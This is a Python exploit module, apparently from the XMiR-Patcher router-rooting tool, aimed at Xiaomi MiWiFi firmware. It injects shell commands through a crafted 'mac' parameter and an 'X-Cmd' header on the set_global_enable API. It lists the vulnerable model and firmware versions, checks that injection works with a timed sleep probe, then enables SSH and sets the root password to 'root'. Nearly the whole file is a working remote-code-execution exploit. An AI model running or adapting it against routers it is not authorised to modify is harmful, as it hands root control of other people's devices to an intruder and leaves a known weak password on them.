#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
connect8.py - XMiR-Patcher exploit module for the 2026 MiWiFi chain:

    POST /cgi-bin/luci/;stok=<stok>/api/device_security/local_access/set_global_enable

The controller reads the whole parameter table at once (bypassing hackCheck /
macaddr validation), upper-cases the `mac` value and interpolates it into a
root-level os.execute("milog.sh -m '...'").  The command itself is passed in
the `X-Cmd` HTTP header, so it keeps its original case.  `;` and `&` in the
mac parameter are consumed by urldecode, hence the `'; $HTTP_X_CMD #` form.

Supported firmware branches (static census, see leafnsand/xiaomi-rp01-root):
RP01 1.0.67 / RP02 1.0.46 / RP03 1.0.63 / RP04 1.0.89 / RP09 1.0.44
RN01 1.0.74 / RN02 1.0.64 / RN04 1.0.94 / RD01 1.0.52 / RD02 1.0.39
RD03V2 2.0.12 / RD08 1.1.96

Use only on a router you own or are explicitly authorized to modify.
"""

import os
import sys
import time

import requests

import xmir_base
from gateway import *

KNOWN_VULNERABLE = {
    "RP01": "1.0.67", "RP02": "1.0.46", "RP03": "1.0.63", "RP04": "1.0.89",
    "RP09": "1.0.44", "RN01": "1.0.74", "RN02": "1.0.64", "RN04": "1.0.94",
    "RD01": "1.0.52", "RD02": "1.0.39", "RD03V2": "2.0.12", "RD08": "1.1.96",
}

MAC_PAYLOAD = "'; $HTTP_X_CMD #"
API_PATH = "API/device_security/local_access/set_global_enable"

web_password = True
if len(sys.argv) > 1 and sys.argv[0].endswith("connect8.py"):
    if sys.argv[1]:
        web_password = sys.argv[1]

try:
    gw = inited_gw
except NameError:
    gw = create_gateway(die_if_sshOk=False, web_login=web_password)


def post_cmd(cmd, timeout=12):
    """Inject one shell command through the X-Cmd HTTP header."""
    url = (f"{gw.web_scheme}://{gw.ip_addr}/cgi-bin/luci/;stok={gw.stok}"
           "/api/device_security/local_access/set_global_enable")
    headers = {
        "User-Agent": gw.user_agent,
        "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
        "X-Cmd": cmd,
    }
    data = {"mac": MAC_PAYLOAD, "enable": "1"}
    try:
        resp = requests.post(
            url, data=data, headers=headers,
            timeout=(gw.con_timeout, timeout), verify=False,
            proxies={"http": None, "https": None},
        )
        return resp.text
    except requests.exceptions.ReadTimeout:
        # A slow command may hold the connection; that is a good sign.
        return ""
    except Exception as exc:
        return f"ERR {type(exc).__name__}: {exc}"


def exploit(cmd):
    return post_cmd(cmd)


# ---------------------------------------------------------------------------
model = (gw.device_name or "").upper()
rom = (gw.rom_version or "").strip()
expected = KNOWN_VULNERABLE.get(model)

if not expected and os.environ.get("XMiR_NEW_SSH_FORCE") != "1":
    raise ExploitNotWorked(
        f"Model {model or '?'} is not in the set_global_enable list; skip connect8")

if expected and rom and expected != rom:
    print(f"NOTE: {model} verified firmware is {expected}, current {rom}; trying anyway")

print("Probing set_global_enable injection (sleep 8) ...")
t0 = time.time()
probe_resp = post_cmd("sleep 8", timeout=20)
elapsed = time.time() - t0
print(f"  elapsed={elapsed:.2f}s resp={str(probe_resp)[:120]}")

if elapsed < 5:
    raise ExploitNotWorked(
        "set_global_enable did not execute commands (code:0 alone is fake success)")

print('Exploit "set_global_enable" detected!')

exec_cmd = exploit
exec_cmd("nvram set ssh_en=1 ; nvram commit")
exec_cmd("""sed -i 's/channel=.*/channel="debug"/g' /etc/init.d/dropbear""")
exec_cmd("mkdir -p /etc/dropbear ; /etc/init.d/dropbear enable")
exec_cmd(r"echo -e 'root\nroot' | passwd root")
print("Run SSH server on port 22 ...")
exec_cmd("/etc/init.d/dropbear restart")
exec_cmd("logger -t XMiR ___completed___")

time.sleep(0.5)
gw.post_connect(exec_cmd)
